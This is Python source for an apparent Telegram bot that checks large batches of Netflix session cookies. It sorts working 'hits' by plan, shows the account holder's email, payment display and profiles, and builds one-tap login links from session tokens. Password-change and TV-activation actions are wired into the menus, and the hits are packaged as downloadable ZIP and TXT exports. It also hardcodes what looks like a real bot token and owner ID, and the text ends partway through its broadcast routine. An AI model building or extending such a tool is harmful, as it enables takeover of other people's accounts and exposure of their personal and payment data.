"""bot.py — Netflix Checker Bot: direct mode, max 30 threads, broadcast, clean UI."""

import asyncio
import contextlib
import html
import io
import logging
import os
import re
import sqlite3
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from pathlib import Path
from urllib.parse import quote

from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import BadRequest, RetryAfter, TelegramError
from telegram.ext import (
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    TypeHandler,
    filters,
)
from telegram.request import HTTPXRequest

from checker import (
    CheckResult,
    auto_parse_cookies,
    build_cookies_txt,
    build_links_txt,
    build_results_txt,
    build_results_zip,
    change_password,
    check_with_retry,
    country_flag,
    country_label,
    extract_all_cookies_from_text,
    format_clean_cookie,
    init_db,
    save_hit_db,
    tv_activate,
)

# ==================== CONFIG ====================

TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "9221086975:AAER8E4LM-KIVcSVcaT1ACLytJ7Xsuie1kE").strip()
OWNER_ID = int(os.environ.get("OWNER_ID", "8014518098"))

ALLOWED_USER_IDS = {
    int(x)
    for x in os.environ.get("ALLOWED_USER_IDS", "").replace(" ", "").split(",")
    if x.strip().isdigit()
}

DATA_DIR = Path(os.environ.get("DATA_DIR", "./data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
DB_PATH = str(DATA_DIR / "hits.db")

# Threads capped at 30 (safe direct mode)
HARD_MAX_THREADS = 30
MAX_THREADS = min(int(os.environ.get("MAX_THREADS", "30")), HARD_MAX_THREADS)
DEFAULT_THREADS = min(int(os.environ.get("DEFAULT_THREADS", "10")), MAX_THREADS)
DEFAULT_RETRIES = int(os.environ.get("DEFAULT_RETRIES", "1"))
MAX_COOKIES_PER_JOB = int(os.environ.get("MAX_COOKIES_PER_JOB", "50000"))
CHECK_TIMEOUT = int(os.environ.get("CHECK_TIMEOUT", "35"))

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    level=os.environ.get("LOG_LEVEL", "INFO"),
)
log = logging.getLogger("nftg")

# ==================== USER TRACKING DB ====================

_USER_DB_LOCK = threading.Lock()


def init_users_db() -> None:
    with _USER_DB_LOCK:
        try:
            conn = sqlite3.connect(DB_PATH, timeout=15)
            conn.execute(
                """CREATE TABLE IF NOT EXISTS bot_users (
                       user_id         INTEGER PRIMARY KEY,
                       username        TEXT,
                       first_name      TEXT,
                       last_name       TEXT,
                       last_seen       TEXT,
                       cookies_checked INTEGER DEFAULT 0
                   )"""
            )
            # safe migration for older DBs
            existing = {r[1] for r in conn.execute("PRAGMA table_info(bot_users)")}
            if "cookies_checked" not in existing:
                try:
                    conn.execute(
                        "ALTER TABLE bot_users ADD COLUMN cookies_checked INTEGER DEFAULT 0"
                    )
                except Exception:
                    pass
            conn.commit()
            conn.close()
        except Exception as exc:
            log.warning("init_users_db failed: %s", exc)


def add_cookies_checked(user_id: int, count: int) -> None:
    """Increment the per-user counter of cookies checked."""
    if not user_id or not count or count <= 0:
        return
    with _USER_DB_LOCK:
        try:
            conn = sqlite3.connect(DB_PATH, timeout=15)
            conn.execute(
                "UPDATE bot_users "
                "SET cookies_checked = COALESCE(cookies_checked, 0) + ? "
                "WHERE user_id = ?",
                (int(count), int(user_id)),
            )
            conn.commit()
            conn.close()
        except Exception as exc:
            log.warning("add_cookies_checked failed: %s", exc)


def track_user(user) -> bool:
    if not user or getattr(user, "is_bot", False):
        return False
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with _USER_DB_LOCK:
        try:
            conn = sqlite3.connect(DB_PATH, timeout=15)
            cur = conn.cursor()
            cur.execute("SELECT 1 FROM bot_users WHERE user_id=?", (user.id,))
            exists = cur.fetchone() is not None
            cur.execute(
                """INSERT INTO bot_users (user_id, username, first_name, last_name, last_seen)
                   VALUES (?,?,?,?,?)
                   ON CONFLICT(user_id) DO UPDATE SET
                       username   = excluded.username,
                       first_name = excluded.first_name,
                       last_name  = excluded.last_name,
                       last_seen  = excluded.last_seen""",
                (
                    user.id,
                    user.username or "",
                    user.first_name or "",
                    user.last_name or "",
                    now,
                ),
            )
            conn.commit()
            conn.close()
            return not exists
        except Exception as exc:
            log.warning("track_user failed: %s", exc)
            return False


def get_all_user_ids() -> list[int]:
    with _USER_DB_LOCK:
        try:
            conn = sqlite3.connect(DB_PATH, timeout=15)
            rows = conn.execute("SELECT user_id FROM bot_users ORDER BY last_seen DESC").fetchall()
            conn.close()
            return [int(r[0]) for r in rows if r and r[0]]
        except Exception as exc:
            log.warning("get_all_user_ids failed: %s", exc)
            return []


def _stats_snapshot() -> dict:
    now = datetime.now()
    cut_24h = (now - timedelta(hours=24)).strftime("%Y-%m-%d %H:%M:%S")
    cut_7d = (now - timedelta(days=7)).strftime("%Y-%m-%d %H:%M:%S")
    cut_30d = (now - timedelta(days=30)).strftime("%Y-%m-%d %H:%M:%S")

    out = {
        "total": 0, "d1": 0, "d7": 0, "d30": 0,
        "recent": [], "total_cookies": 0,
    }
    with _USER_DB_LOCK:
        try:
            conn = sqlite3.connect(DB_PATH, timeout=15)
            cur = conn.cursor()
            cur.execute("SELECT COUNT(*) FROM bot_users")
            out["total"] = cur.fetchone()[0]
            cur.execute("SELECT COUNT(*) FROM bot_users WHERE last_seen >= ?", (cut_24h,))
            out["d1"] = cur.fetchone()[0]
            cur.execute("SELECT COUNT(*) FROM bot_users WHERE last_seen >= ?", (cut_7d,))
            out["d7"] = cur.fetchone()[0]
            cur.execute("SELECT COUNT(*) FROM bot_users WHERE last_seen >= ?", (cut_30d,))
            out["d30"] = cur.fetchone()[0]
            cur.execute("SELECT COALESCE(SUM(cookies_checked), 0) FROM bot_users")
            out["total_cookies"] = int(cur.fetchone()[0] or 0)
            cur.execute(
                "SELECT user_id, username, first_name, last_name, last_seen, "
                "       COALESCE(cookies_checked, 0) "
                "FROM bot_users ORDER BY last_seen DESC LIMIT 10"
            )
            out["recent"] = cur.fetchall()
            conn.close()
        except Exception as exc:
            log.warning("_stats_snapshot failed: %s", exc)
    return out


def get_user_cookies_checked(user_id: int) -> int:
    with _USER_DB_LOCK:
        try:
            conn = sqlite3.connect(DB_PATH, timeout=15)
            row = conn.execute(
                "SELECT COALESCE(cookies_checked, 0) FROM bot_users WHERE user_id = ?",
                (int(user_id),),
            ).fetchone()
            conn.close()
            return int(row[0]) if row else 0
        except Exception as exc:
            log.warning("get_user_cookies_checked failed: %s", exc)
            return 0


# ==================== MENU ====================

MENU_CHECK = "🍿 Check Cookies"
MENU_SETTINGS = "⚙️ Settings"
MENU_STATUS = "📊 Status"
MENU_HITS = "🏆 Hits"
MENU_EXPORT = "📥 Export"
MENU_TV = "📺 TV Activate"
MENU_PASSWORD = "🔐 Password"
MENU_HELP = "❓ Help"

MENU_BUTTONS = {
    MENU_CHECK, MENU_SETTINGS, MENU_STATUS,
    MENU_HITS, MENU_EXPORT, MENU_TV, MENU_PASSWORD, MENU_HELP,
}

REPLY_KEYBOARD = ReplyKeyboardMarkup(
    [
        [MENU_CHECK, MENU_STATUS],
        [MENU_SETTINGS, MENU_HITS],
        [MENU_EXPORT, MENU_TV],
        [MENU_PASSWORD, MENU_HELP],
    ],
    resize_keyboard=True,
    input_field_placeholder="Paste cookie or send .txt/.json/.zip…",
)

# ==================== STATE ====================

class State:
    def __init__(self):
        self.flows = {}
        self.jobs = {}
        self.jobs_by_no = {}
        self.last_job = {}
        self.hits = {}
        self.hit_counter = 0
        self.hit_order = []
        self.default_threads = DEFAULT_THREADS
        self.default_retries = DEFAULT_RETRIES

    def add_hit(self, result: CheckResult) -> int:
        self.hit_counter += 1
        hid = self.hit_counter
        self.hits[hid] = result
        self.hit_order.append(hid)
        if len(self.hit_order) > 2000:
            old = self.hit_order[:1000]
            self.hit_order = self.hit_order[1000:]
            for k in old:
                self.hits.pop(k, None)
        return hid

    def get_hit(self, hid: int):
        return self.hits.get(hid)

    def recent_hits_with_ids(self, n: int = 30):
        out = []
        for h in reversed(self.hit_order[-n:]):
            if h in self.hits:
                out.append((h, self.hits[h]))
        return out


ST = State()


@dataclass
class CheckJob:
    chat_id: int
    cookies: list
    threads: int
    retries: int
    user_id: int = 0
    mode: str = "single"
    bulk_file: bool = False
    stop: threading.Event = field(default_factory=threading.Event)
    done: bool = False
    results: list = field(default_factory=list)
    total: int = 0
    checked: int = 0
    active: int = 0
    on_hold: int = 0
    free: int = 0
    invalid: int = 0
    error: int = 0
    blocked: int = 0
    bad: int = 0
    ultra: int = 0
    premium: int = 0
    standard: int = 0
    basic: int = 0
    other: int = 0
    plan_premium: int = 0
    plan_standard: int = 0
    plan_standard_ads: int = 0
    plan_basic: int = 0
    plan_mobile: int = 0
    plan_other: int = 0
    started: float = 0.0
    message_id: int = None
    job_no: int = 0
    last_error: str = ""

    def __post_init__(self):
        self.total = len(self.cookies)


def _bump_tier(job: CheckJob, tier: str):
    t = (tier or "").upper()
    if t == "ULTRA_PREMIUM":
        job.ultra += 1
    elif t == "PREMIUM":
        job.premium += 1
    elif t == "STANDARD":
        job.standard += 1
    elif t == "BASIC":
        job.basic += 1
    else:
        job.other += 1


def _bump_plan(job: CheckJob, plan: str):
    p = (plan or "").strip().lower()
    if p == "premium":
        job.plan_premium += 1
    elif p == "standard":
        job.plan_standard += 1
    elif p == "standard with ads":
        job.plan_standard_ads += 1
    elif p == "basic":
        job.plan_basic += 1
    elif p == "mobile":
        job.plan_mobile += 1
    else:
        job.plan_other += 1


# ==================== AUTH ====================

def restricted(func):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        u = update.effective_user
        c = update.effective_chat
        m = update.effective_message
        if not u or not c:
            return
        if c.type not in ("private", "group", "supergroup"):
            if m:
                await m.reply_text("💬 Unsupported chat type.")
            return
        if ALLOWED_USER_IDS and u.id not in ALLOWED_USER_IDS and u.id != OWNER_ID:
            if m:
                await m.reply_text(
                    f"🚫 <b>Access denied.</b>\n\nYour ID: <code>{u.id}</code>",
                    parse_mode=ParseMode.HTML,
                )
            return
        return await func(update, ctx)

    wrapper.__name__ = func.__name__
    return wrapper


# ==================== FORMATTING ====================

def esc(v) -> str:
    return html.escape(str(v), quote=False)


def esc_url(v) -> str:
    return html.escape(str(v), quote=True)


def unesc(v) -> str:
    return html.unescape(str(v))


def fmt_duration(seconds: float) -> str:
    s = max(0, int(seconds))
    if s < 60:
        return f"{s}s"
    if s < 3600:
        return f"{s // 60}m {s % 60:02d}s"
    return f"{s // 3600}h {(s % 3600) // 60}m"


def progress_bar(pct: float, width: int = 20) -> str:
    filled = max(0, min(width, int(round(width * pct / 100))))
    return "█" * filled + "░" * (width - filled)


def _tier_badge(tier: str) -> str:
    return {
        "ULTRA_PREMIUM": "👑 ULTRA PREMIUM",
        "PREMIUM": "⭐ PREMIUM",
        "STANDARD": "✳️ STANDARD",
        "BASIC": "✴️ BASIC",
    }.get(tier, f"🔸 {tier}")


def _nftoken_of(r: CheckResult) -> str:
    tok = getattr(r, "nftoken", None)
    if tok and str(tok).strip() not in ("N/A", "", "None"):
        return str(tok).strip()
    for u in (
        getattr(r, "pc_url", ""),
        getattr(r, "phone_url", ""),
        getattr(r, "login_url", ""),
    ):
        if u and "nftoken=" in u:
            val = u.split("nftoken=", 1)[1].split("&", 1)[0]
            if val:
                return val
    return ""


def _encode_token(token: str) -> str:
    token = (token or "").strip()
    if not token:
        return ""
    if "%" in token:
        return token
    return quote(token, safe="")


def _build_nft_url(base: str, r: CheckResult) -> str:
    tok = _nftoken_of(r)
    if not tok:
        return ""
    return f"{base}?nftoken={_encode_token(tok)}"


def _pc_login_url(r: CheckResult) -> str:
    url = _build_nft_url("https://netflix.com/login", r)
    if url:
        return url
    if r.login_url and r.login_url != "N/A" and "login" not in r.login_url:
        return r.login_url
    return "https://www.netflix.com/login"


def _mob_login_url(r: CheckResult) -> str:
    url = _build_nft_url("https://netflix.com/login", r)
    if url:
        return url
    return "https://www.netflix.com/unsupported"


def _tv_login_url(r: CheckResult) -> str:
    url = _build_nft_url("https://www.netflix.com/tv2", r)
    if url:
        return url
    return "https://www.netflix.com/tv"


def _cookie_copy_line(r: CheckResult) -> str:
    """Return NetflixId (plus SecureNetflixId if needed) for tap-to-copy."""
    parsed = auto_parse_cookies(r.cookie or "")
    nfid = parsed.get("NetflixId", "")
    snfid = parsed.get("SecureNetflixId", "")
    if not nfid:
        m = re.search(r"NetflixId=([^;\s]+)", r.cookie or "")
        if m:
            nfid = m.group(1)
    if not nfid:
        nfid = _nftoken_of(r)
    if not nfid:
        return ""

    if nfid.lower().startswith("v%3d") or nfid.lower().startswith("v=3"):
        return f"NetflixId={nfid}"

    if snfid:
        return f"NetflixId={nfid}; SecureNetflixId={snfid}"

    return f"NetflixId={nfid}"


def progress_text(job: CheckJob) -> str:
    elapsed = max(time.monotonic() - job.started, 0.001)
    rate_min = (job.checked / elapsed) * 60
    pct = (job.checked / job.total * 100) if job.total else 0

    lines = [
        f"⏳ <b>Checking cookies…</b>  <b>{pct:.0f}%</b> ({job.checked}/{job.total})",
        f"<code>{progress_bar(pct, 20)}</code>",
        "",
        f"⚡ <b>{fmt_duration(elapsed)}</b> • <b>{rate_min:.1f} acc/min</b>",
        "────────────────────",
        f"✅ Hits: <b>{job.active}</b>   |  ❌ Invalid: <b>{job.invalid}</b>",
        f"⏸️ Hold: <b>{job.on_hold}</b>    |  ⚠️ Errors: <b>{job.error}</b>",
        f"🔓 Free: <b>{job.free}</b>    |  🚫 Blocked: <b>{job.blocked}</b>",
        "────────────────────",
        f"👥 Workers: <b>{job.threads}</b>  •  🔄 Retries: <b>{job.retries}</b>",
        "🌐 Mode: <b>Direct</b>",
    ]
    if job.last_error:
        lines.append(f"⚠️ Last: <code>{esc(job.last_error[:90])}</code>")
    return "\n".join(lines)


def summary_text(job: CheckJob) -> str:
    elapsed = max(time.monotonic() - job.started, 0.001) if job.started else 0.0
    rate_min = (job.checked / elapsed * 60) if elapsed > 0 else 0.0
    premium_total = job.premium + job.ultra
    invalid_total = job.invalid + job.bad + job.error + job.blocked

    last_err = ""
    if job.last_error:
        raw = str(job.last_error).strip()
        if ":" in raw:
            code, _, msg = raw.partition(":")
            code = code.strip()
            msg = msg.strip()
            last_err = f"{code} ({msg})" if msg else code
        else:
            last_err = raw

    lines = [
        f"⚡ <b>{fmt_duration(elapsed)}</b> • <b>{rate_min:.1f} acc/min</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        "📊 <b>BULK CHECK SUMMARY</b>",
        "",
        f"✅ Active Hits: <b>{job.active}</b> (🌟 <b>{premium_total}</b> Premium)",
        f"⏸️ On Hold: <b>{job.on_hold}</b>",
        f"🔒 Free: <b>{job.free}</b>",
        f"❌ Invalid/Expired: <b>{invalid_total}</b>",
        "",
        "💎 <b>Tier Breakdown</b>",
        f"👑 <b>{job.ultra}</b>  |  ⭐ <b>{job.premium}</b>  |  "
        f"✳️ <b>{job.standard}</b>  |  ✴️ <b>{job.basic}</b>  |  "
        f"🔸 <b>{job.other}</b>",
    ]

    if last_err:
        lines.extend(["", f"⚠️ Last Error: <code>{esc(last_err[:150])}</code>"])

    if job.stop.is_set():
        lines.extend(["", "🛑 <i>Stopped by user — counts may be incomplete.</i>"])

    return "\n".join(lines)


def format_nonhit(r: CheckResult) -> str:
    icon = {
        "EXPIRED": "🔴", "INVALID": "🔴",
        "BLOCKED": "🚫", "ERROR": "⚠️",
    }.get((r.status or "").upper(), "⚪️")
    return (
        f"{icon} <b>{esc(r.status)}</b>\n"
        "────────────────────\n"
        f"📧 {esc(r.email)}\n"
        f"📝 {esc(r.msg or '')}\n\n"
        f"🍪 <code>{esc((r.cookie or '')[:1200])}</code>"
    )


def hit_keyboard(hid: int, r: CheckResult) -> InlineKeyboardMarkup:
    pc_url = _pc_login_url(r)
    mob_url = _mob_login_url(r)
    tv_url = _tv_login_url(r)
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton("💻 PC Login", url=pc_url),
                InlineKeyboardButton("📱 Phone Login", url=mob_url),
            ],
            [
                InlineKeyboardButton("📺 TV Login", url=tv_url),
                InlineKeyboardButton("🔐 PW", callback_data=f"h:pw:{hid}"),
            ],
            [
                InlineKeyboardButton("📺 TV Code", callback_data=f"h:tv:{hid}"),
            ],
        ]
    )


def format_hit(r: CheckResult) -> str:
    icon = {"HIT": "🟢", "ON_HOLD": "🟡", "FREE": "🔵"}.get(r.status, "⚪️")
    badge = _tier_badge(r.tier)
    cd = country_label(r.country_code, r.country_name)

    lines = [
        f"{icon} <b>{esc(r.status)}</b> · {badge}",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"📧 {esc(unesc(r.email))}",
        f"🌍 {esc(cd)}",
    ]
    if r.plan and r.plan not in ("UNKNOWN", "N/A", "Unknown"):
        lines.append(f"🎬 Plan: <b>{esc(r.plan)}</b>")
    if r.video_quality not in ("N/A", ""):
        lines.append(f"📺 Quality: <b>{esc(r.video_quality)}</b> × {esc(r.screens)} screens")
    if r.profiles:
        plural = "profile" if r.profiles == 1 else "profiles"
        pnames = ""
        if r.profile_names and r.profile_names != "N/A":
            pnames = f": <i>{esc(unesc(r.profile_names[:70]))}</i>"
        lines.append(f"👥 {r.profiles} {plural}{pnames}")
    if r.extra_members:
        lines.append(f"➕ Extra members: {r.extra_members}")
    if r.card_display not in ("N/A", ""):
        lines.append(f"🏦 Payment: {esc(unesc(r.card_display))}")
    if r.member_since not in ("Unknown", "N/A", ""):
        lines.append(f"🗓 Member since: {esc(unesc(r.member_since))}")
    if r.member_status and r.member_status != "N/A":
        lines.append(f"📌 Status: {esc(r.member_status)}")

    cookie_line = _cookie_copy_line(r)
    if cookie_line:
        lines.append("")
        lines.append("🍪")
        lines.append(f"<code>{esc(cookie_line)}</code>")

    pc_url = _pc_login_url(r)
    mob_url = _mob_login_url(r)
    tv_url = _tv_login_url(r)

    lines.extend([
        "",
        "🔗 Quick Login",
        f'💻 PC: <a href="{esc_url(pc_url)}">Open PC Login</a>',
        f'📱 Phone: <a href="{esc_url(mob_url)}">Open Phone Login</a>',
        f'📺 TV: <a href="{esc_url(tv_url)}">Open TV Login</a>',
    ])

    return "\n".join(lines)


async def extract_raw_texts(msg) -> list:
    if not msg:
        return []
    texts = []
    if msg.document:
        doc = msg.document
        name = (doc.file_name or "").lower()
        mime = doc.mime_type or ""
        allowed = (
            name.endswith((".txt", ".json", ".csv", ".zip", ".log"))
            or mime.startswith("text/")
            or "json" in mime
        )
        if not allowed:
            return []
        if doc.file_size and doc.file_size > 25 * 1024 * 1024:
            return []
        data = await (await doc.get_file()).download_as_bytearray()
        b = bytes(data)
        if name.endswith(".zip"):
            try:
                with zipfile.ZipFile(io.BytesIO(b), "r") as z:
                    for info in z.infolist():
                        if info.is_dir():
                            continue
                        fn = info.filename.lower()
                        if fn.endswith((".txt", ".json", ".csv", ".log")):
                            texts.append(z.read(info.filename).decode("utf-8-sig", "ignore"))
            except Exception as exc:
                log.warning("zip parse failed: %s", exc)
        else:
            texts.append(b.decode("utf-8-sig", "ignore"))
    if msg.text:
        texts.append(msg.text)
    if msg.caption and msg.caption != (msg.text or ""):
        texts.append(msg.caption)
    return texts


async def extract_cookies_from_msg(msg) -> list:
    texts = await extract_raw_texts(msg)
    cookies = []
    for t in texts:
        cookies.extend(extract_all_cookies_from_text(t))
    return dedupe(cookies)


def dedupe(items):
    seen, out = set(), []
    for x in items:
        x = (x or "").strip()
        if x and x not in seen:
            seen.add(x)
            out.append(x)
    return out


async def send_results_zip(bot, chat_id: int, results: list, job_no: int = 0, caption: str = ""):
    pack = [r for r in results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        return False
    buf = build_results_zip(pack)
    buf.seek(0)
    fname = f"Hits_Netflix_{job_no or int(time.time())}.zip"
    try:
        await asyncio.wait_for(
            bot.send_document(
                chat_id,
                document=buf,
                filename=fname,
                caption=caption or f"📦 <b>{len(pack)}</b> accounts (ZIP + tiers + flags)",
                parse_mode=ParseMode.HTML,
            ),
            timeout=30,
        )
        return True
    except Exception as exc:
        log.warning("zip send failed: %s", exc)
        return False


async def send_results_txt(bot, chat_id: int, results: list, job_no: int = 0, caption: str = ""):
    pack = [r for r in results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        return False
    data = build_results_txt(pack)
    buf = io.BytesIO(data)
    fname = f"Hits_Netflix_{job_no or int(time.time())}.txt"
    try:
        await asyncio.wait_for(
            bot.send_document(
                chat_id,
                document=buf,
                filename=fname,
                caption=caption or f"📄 <b>{len(pack)}</b> accounts (TXT + links)",
                parse_mode=ParseMode.HTML,
            ),
            timeout=30,
        )
        return True
    except Exception as exc:
        log.warning("txt send failed: %s", exc)
        return False


async def send_cookies_txt(bot, chat_id: int, results: list, job_no: int = 0, caption: str = ""):
    pack = [r for r in results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        return False
    data = build_cookies_txt(pack)
    buf = io.BytesIO(data)
    fname = f"Hits_Netflix_Cookies_{job_no or int(time.time())}.txt"
    try:
        await asyncio.wait_for(
            bot.send_document(
                chat_id,
                document=buf,
                filename=fname,
                caption=caption or f"🍪 <b>{len(pack)}</b> cookies only (TXT)",
                parse_mode=ParseMode.HTML,
            ),
            timeout=30,
        )
        return True
    except Exception as exc:
        log.warning("cookies txt send failed: %s", exc)
        return False


async def send_links_txt(bot, chat_id: int, results: list, job_no: int = 0, caption: str = ""):
    pack = [r for r in results if r.status in ("HIT", "ON_HOLD", "FREE")]
    if not pack:
        return False
    data = build_links_txt(pack)
    buf = io.BytesIO(data)
    fname = f"Hits_Netflix_Links_{job_no or int(time.time())}.txt"
    try:
        await asyncio.wait_for(
            bot.send_document(
                chat_id,
                document=buf,
                filename=fname,
                caption=caption or f"🔗 <b>{len(pack)}</b> login links (TXT)",
                parse_mode=ParseMode.HTML,
            ),
            timeout=30,
        )
        return True
    except Exception as exc:
        log.warning("links txt send failed: %s", exc)
        return False


# ==================== JOB RUNNER ====================

async def _progress_reporter(bot, chat_id: int, job: CheckJob):
    while not job.done:
        await asyncio.sleep(2.5)
        if job.done or not job.message_id:
            continue
        try:
            await bot.edit_message_text(
                progress_text(job),
                chat_id=chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        except RetryAfter as e:
            await asyncio.sleep(float(e.retry_after))
        except (BadRequest, TelegramError):
            pass
        except Exception as exc:
            log.warning("progress error: %s", exc)


async def _run_job(bot, job: CheckJob):
    job.started = time.monotonic()
    reporter = asyncio.create_task(_progress_reporter(bot, job.chat_id, job))

    ck_queue = asyncio.Queue()
    for c in job.cookies:
        ck_queue.put_nowait(c)

    if job.message_id:
        with contextlib.suppress(TelegramError):
            await bot.edit_message_text(
                progress_text(job),
                chat_id=job.chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )

    async def worker():
        while True:
            try:
                cookie = ck_queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            if job.stop.is_set():
                return

            try:
                result = await asyncio.wait_for(
                    asyncio.to_thread(
                        check_with_retry,
                        cookie,
                        job.retries,
                        job.stop,
                    ),
                    timeout=CHECK_TIMEOUT,
                )
            except asyncio.TimeoutError:
                result = CheckResult(
                    status="ERROR",
                    msg=f"Timeout after {CHECK_TIMEOUT}s",
                    cookie=format_clean_cookie(cookie),
                )
            except Exception as e:
                result = CheckResult(
                    status="ERROR",
                    msg=f"{type(e).__name__}: {e}",
                    cookie=format_clean_cookie(cookie),
                )

            job.checked += 1
            job.results.append(result)
            st = (result.status or "ERROR").upper()

            if st == "HIT":
                job.active += 1
                _bump_tier(job, result.tier)
                _bump_plan(job, result.plan)
                save_hit_db(result, DB_PATH)
            elif st == "ON_HOLD":
                job.on_hold += 1
                save_hit_db(result, DB_PATH)
            elif st == "FREE":
                job.free += 1
                save_hit_db(result, DB_PATH)
            elif st in ("EXPIRED", "INVALID"):
                job.invalid += 1
                job.last_error = f"{st}: {result.msg}"
            elif st == "BLOCKED":
                job.blocked += 1
                job.last_error = f"BLOCKED: {result.msg}"
            elif st == "ERROR":
                job.error += 1
                job.last_error = result.msg or "ERROR"
            else:
                job.bad += 1
                job.last_error = result.msg or st

    workers = [asyncio.create_task(worker()) for _ in range(job.threads)]
    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        job.done = True
        reporter.cancel()
        with contextlib.suppress(BaseException):
            await reporter
        # Record cookies checked for /stats (only cookies that produced a result)
        if job.user_id and job.checked > 0:
            with contextlib.suppress(Exception):
                await asyncio.to_thread(add_cookies_checked, job.user_id, job.checked)

    ST.last_job[job.chat_id] = job
    ST.jobs_by_no[job.job_no] = job
    if len(ST.jobs_by_no) > 50:
        for k in list(ST.jobs_by_no.keys())[:-50]:
            ST.jobs_by_no.pop(k, None)

    try:
        if job.mode == "single":
            r = job.results[0] if job.results else CheckResult(status="ERROR", msg="No result")
            if r.status in ("HIT", "ON_HOLD", "FREE"):
                hid = ST.add_hit(r)
                text = format_hit(r)
                kb = hit_keyboard(hid, r)
            else:
                text = format_nonhit(r)
                kb = None
            if job.message_id:
                await bot.edit_message_text(
                    text,
                    chat_id=job.chat_id,
                    message_id=job.message_id,
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                    reply_markup=kb,
                )
            else:
                await bot.send_message(
                    job.chat_id, text,
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                    reply_markup=kb,
                )
            return

        pack = [r for r in job.results if r.status in ("HIT", "ON_HOLD", "FREE")]
        text = summary_text(job)
        kb = InlineKeyboardMarkup(
            [
                [
                    InlineKeyboardButton("📦 ZIP", callback_data=f"res:zip:{job.job_no}"),
                    InlineKeyboardButton("📄 TXT", callback_data=f"res:txt:{job.job_no}"),
                ],
                [
                    InlineKeyboardButton("🍪 Cookies TXT", callback_data=f"res:cookies:{job.job_no}"),
                    InlineKeyboardButton("🔗 Login Links TXT", callback_data=f"res:links:{job.job_no}"),
                ],
            ]
        )
        if job.message_id:
            with contextlib.suppress(TelegramError):
                await bot.edit_message_text(
                    text,
                    chat_id=job.chat_id,
                    message_id=job.message_id,
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                    reply_markup=kb,
                )
        else:
            await bot.send_message(
                job.chat_id, text,
                parse_mode=ParseMode.HTML,
                reply_markup=kb,
            )

        if pack:
            await send_results_zip(
                bot,
                job.chat_id,
                pack,
                job_no=job.job_no,
                caption=(
                    f"📦 <b>Hits_Netflix_{job.job_no}.zip</b>\n"
                    f"Checked: <b>{job.total}</b> · Hits: <b>{job.active}</b>\n"
                    f"Tier folders inside"
                ),
            )
            await send_results_txt(
                bot,
                job.chat_id,
                pack,
                job_no=job.job_no,
                caption=(
                    f"📄 <b>Hits_Netflix_{job.job_no}.txt</b>\n"
                    f"Checked: <b>{job.total}</b> · Hits: <b>{job.active}</b>\n"
                    f"Flags + cookies + PC/TV/MOB links"
                ),
            )
    except Exception as exc:
        log.exception("final send failed: %s", exc)
        with contextlib.suppress(TelegramError):
            await bot.send_message(
                job.chat_id,
                f"⚠️ Finished but final export failed: <code>{esc(exc)}</code>",
                parse_mode=ParseMode.HTML,
            )


async def launch_job(update, ctx, cookies, mode="single", bulk_file=False):
    chat_id = update.effective_chat.id
    msg = update.effective_message
    existing = ST.jobs.get(chat_id)
    if existing and not existing.done:
        await msg.reply_text(
            "⚠️ A job is already running here.\n"
            "Use /stop to cancel it first, or /status to view progress."
        )
        return
    cookies = dedupe(cookies)[:MAX_COOKIES_PER_JOB]
    if not cookies:
        await msg.reply_text("❌ No usable cookies found.")
        return

    if len(cookies) == 1 and not bulk_file:
        mode = "single"
    else:
        mode = "bulk"

    job_no = int(time.time()) % 10000
    job = CheckJob(
        chat_id=chat_id,
        cookies=cookies,
        threads=max(1, min(ST.default_threads, MAX_THREADS)),
        retries=max(1, min(ST.default_retries, 3)),
        user_id=(update.effective_user.id if update.effective_user else 0),
        mode=mode,
        bulk_file=bulk_file,
        job_no=job_no,
    )
    ST.jobs[chat_id] = job

    mode_label = "Single (chat)" if mode == "single" else "Bulk (ZIP + TXT + flags)"
    status = await msg.reply_text(
        "🚀 <b>Check Started</b>\n"
        "────────────────────\n"
        f"📦 Mode: <b>{mode_label}</b>\n"
        f"🍪 Cookies: <b>{job.total}</b>\n"
        f"👥 Workers: <b>{job.threads}</b>\n"
        f"🔄 Retries: <b>{job.retries}</b>\n"
        f"🌐 Mode: <b>Direct</b>\n"
        f"⏱ Timeout/item: <b>{CHECK_TIMEOUT}s</b>",
        parse_mode=ParseMode.HTML,
    )
    job.message_id = status.message_id
    asyncio.create_task(_run_job(ctx.bot, job))


# ==================== BROADCAST ====================

async def _run_broadcast(ctx, status_msg, source_msg, text):
    user_ids = get_all_user_ids()
    total = len(user_ids)
    sent = 0
    failed = 0

    for idx, uid in enumerate(user_ids, 1):
        try:
            if source_msg is not None:
                await ctx.bot.copy_message(
                    chat_id=uid,
                    from_chat_id=source_msg.chat_id,
                    message_id=source_msg.message_id,
                )
            else:
                await ctx.bot.send_message(
                    uid, text,
                    parse_mode=ParseMode.HTML,
                    disable_web_page_preview=True,
                )
            sent += 1
        except RetryAfter as e:
            await asyncio.sleep(float(e.retry_after) + 1)
            try:
                if source_msg is not None:
                    await ctx.bot.copy_message(
                        chat_id=uid,
                        from_chat_id=source_msg.chat_id,
                        message_id=source_msg.message_id,
                    )
                else:
                    await ctx.bot.send_message(
                        uid, text,
                        parse_mode=ParseMode.HTML,
                        disable_web_page_preview=True,
                    )
                sent += 1
            except Exception:
                failed += 1
